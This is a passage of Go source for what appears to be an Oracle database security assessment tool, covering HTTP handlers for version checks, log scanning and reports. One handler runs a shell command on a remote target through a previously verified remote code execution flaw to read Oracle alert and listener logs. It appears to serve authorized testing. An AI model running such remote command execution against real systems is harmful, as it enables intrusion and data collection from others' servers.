		"ok": true, "result": res, "verdict_text": res.VerdictText, "level": res.Level,
	})
}

func handleAssess(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Version string `json:"version"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	if strings.TrimSpace(req.Version) == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请输入数据库版本号"})
		return
	}
	res := assessVersion(req.Version)
	state.Lock()
	if state.Host == nil {
		state.Host = &HostState{}
	}
	state.Host.Assess = &res
	state.Unlock()
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "result": res})
}

func handleBinary(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Path string `json:"path"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	if strings.TrimSpace(req.Path) == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请输入 Oracle 二进制路径"})
		return
	}
	res := checkOracleBinary(req.Path)
	state.Lock()
	if state.Host == nil {
		state.Host = &HostState{}
	}
	state.Host.Binary = &res
	state.Unlock()
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "result": res})
}

func handleLogs(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Dirs []string `json:"dirs"`
		Dir1 string   `json:"dir1"`
		Dir2 string   `json:"dir2"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	dirs := req.Dirs
	dirs = append(dirs, req.Dir1, req.Dir2)
	clean := []string{}
	for _, d := range dirs {
		if strings.TrimSpace(d) != "" {
			clean = append(clean, d)
		}
	}
	if len(clean) == 0 {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请填写日志目录或文件路径"})
		return
	}
	runID := beginLogRun()
	res := scanLogs(clean)
	commitLogRun(runID, res.Hits, res.Stats, res.Errors)
	jsonResponse(w, 200, map[string]interface{}{
		"ok": true, "hits": res.Hits, "stats": res.Stats, "errors": res.Errors,
	})
}

func handleLogsAuto(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	if !consentSigned() {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "请先确认用户须知"})
		return
	}
	state.Lock()
	verified := state.Verify
	state.Unlock()
	if verified == nil || !verified.ConsoleReady {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "请先完成 RCE 探测验证并成功回显，再自动获取目标日志"})
		return
	}
	runID := beginLogRun()
	cmd := `. /tmp/v;for f in $(find $ORACLE_BASE/diag -name 'alert_*.log' -o -name listener.log 2>/dev/null|head -5);do echo ===$f===;tail -n 200 $f;done`
	host, port, _, _ := parseVerifyTarget(verified.Target, verified.Service)
	useLocal := verified.CallbackURL == "" && (host == "127.0.0.1" || host == "localhost" || host == "::1") && detectLab().Online
	raw, err := runTargetCommand(r.Context(), host, port, verified.Service, cmd, 64, 120*time.Millisecond, 5*time.Second, useLocal, verified.CallbackURL)
	if err != nil {
		jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "自动获取目标日志失败: " + err.Error()})
		return
	}
	text, _ := parseWrappedOutput(raw)
	hits := parseLogText(text, "自动采集 "+verified.Target)
	stats := map[string]int{"files": 1, "lines": len(strings.Split(text, "\n")), "hits": len(hits), "high": 0}
	for _, h := range hits {
		if h.Level == "high" {
			stats["high"]++
		}
	}
	commitLogRun(runID, hits, stats, []string{"来源：RCE 探测目标 " + verified.Target + "；内容：" + strings.SplitN(text, "\n", 2)[0]})
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "hits": hits, "stats": stats, "source": verified.Target})
}

func handleReport(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Outdir string `json:"outdir"`
		Open   bool   `json:"open"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	outdir := strings.TrimSpace(req.Outdir)
	if outdir == "" {
		outdir = filepath.Join(baseDir, "reports")
	}
	if err := os.MkdirAll(outdir, 0755); err != nil {
		jsonResponse(w, 500, map[string]interface{}{"ok": false, "error": "创建输出目录失败: " + err.Error()})
		return
	}
	path := filepath.Join(outdir, reportFilename(time.Now()))
	state.Lock()
	snap := ReportSnapshot{
		Scan: state.Scan, Verify: state.Verify, Host: state.Host,
		Logs: state.Logs, LogStats: state.LogStats, LogErrors: state.LogErrors,
		AppName: appName, AppVer: appVer,
	}
	encoded, err := json.Marshal(snap)
	state.Unlock()
	if err != nil {
		jsonResponse(w, 500, map[string]interface{}{"ok": false, "error": "报告快照失败"})
		return
	}
	_ = json.Unmarshal(encoded, &snap)
	if err := buildReport(snap, path); err != nil {
		jsonResponse(w, 500, map[string]interface{}{"ok": false, "error": "生成报告失败: " + err.Error()})
		return
	}
	state.Lock()
	state.LastReport = path
	state.Unlock()
	if req.Open {
		go openPath(path)
	}
	jsonResponse(w, 200, map[string]interface{}{
		"ok": true, "path": path,
		"counts": map[string]interface{}{"scan": len(snap.Scan), "verify": snap.Verify != nil, "logs": len(snap.Logs)},
	})
}

func handleOpen(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		Path string `json:"path"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	p := strings.TrimSpace(req.Path)
	if p == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "路径为空"})
		return
	}
	if _, err := os.Stat(p); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "路径不存在: " + err.Error()})
		return
	}
	go openPath(p)
	jsonResponse(w, 200, map[string]interface{}{"ok": true})
}

func openPath(path string) {
	if runtime.GOOS == "windows" {
		if st, err := os.Stat(path); err == nil && st.IsDir() {
			_ = exec.Command("explorer.exe", path).Start()
			return
		}
		_ = exec.Command("cmd", "/c", "start", "", path).Start()
		return
	}
	_ = exec.Command("xdg-open", path).Start()
}
